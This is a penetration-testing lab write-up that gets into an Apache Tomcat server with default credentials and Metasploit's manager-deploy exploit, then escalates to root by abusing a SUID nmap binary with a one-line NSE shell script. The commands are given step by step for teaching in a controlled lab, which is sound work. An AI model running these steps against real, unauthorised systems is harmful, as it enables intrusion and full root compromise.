# Privilege Escalation Lab – Apache Tomcat Exploitation & SUID Abuse

## Overview

This project demonstrates a full penetration testing workflow against a vulnerable machine, focusing on service enumeration, credential discovery, exploitation, and privilege escalation.

The target system was identified running an Apache Tomcat service, which was exploited using Metasploit. After gaining initial access, privilege escalation was achieved by abusing a SUID-enabled Nmap binary.

---

## Target Information

* Target IP: 192.168.0.20
* Attacker Machine: Kali Linux
* Environment: Local Lab

---

## Service Enumeration

A targeted scan was performed against port 8180 to identify the running service:

```bash
sudo nmap -sCV -p8180 192.168.0.20 -oN escaneo_8180.txt
```

The scan revealed an Apache Tomcat service running on port 8180.

---

## Credential Discovery

Metasploit was used to identify valid credentials for the Tomcat manager interface:

```bash
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 192.168.0.20
set RPORT 8180
run
```

Valid credentials discovered:

```
tomcat:tomcat
```

---

## Exploitation

The Tomcat Manager application was exploited using Metasploit:

```bash
use exploit/multi/http/tomcat_mgr_deploy
set HttpUsername tomcat
set HttpPassword tomcat
set RHOSTS 192.168.0.20
set RPORT 8180
set TARGET 1
exploit
```

A Meterpreter session was successfully established.

---

## Post-Exploitation

Once access was obtained, a shell was spawned:

```bash
shell
```

Verification:

```bash
whoami
id
uname -a
```

The user was identified as a low-privileged user (`tomcat55`).

---

## Privilege Escalation

### SUID Enumeration

```bash
find / -perm -4000 2>/dev/null
```

A vulnerable binary was identified:

```
/usr/bin/nmap
```

### Permission Check

```bash
ls -l /usr/bin/nmap
```

Output confirms SUID:

```
-rwsr-xr-x 1 root root ... /usr/bin/nmap
```

---

## Exploitation of SUID Nmap

A custom NSE script was used to execute a root shell:

```bash
echo 'os.execute("/bin/sh")' > /tmp/shell.nse
nmap --script=/tmp/shell.nse localhost
```

---

## Privilege Escalation Successful

Verification:

```bash
whoami
```

Output:

```
root
```

---

## Evidence

The following files were generated during the assessment:

```
evidence/
├── escaneo_8180.txt
├── metasploit_session.txt
├── privesc.txt
```

* `escaneo_8180.txt`: Nmap scan results
* `metasploit_session.txt`: Full Metasploit session log using `spool`
* `privesc.txt`: Documented privilege escalation steps

---

## Key Takeaways

* Proper enumeration is critical before exploitation
* Default credentials remain a common vulnerability
* SUID binaries can lead to full system compromise
* Understanding system behavior is more important than tool usage

---

## Disclaimer

This project was conducted in a controlled lab environment for educational purposes only.

---

## Author

Emiliano Martinha
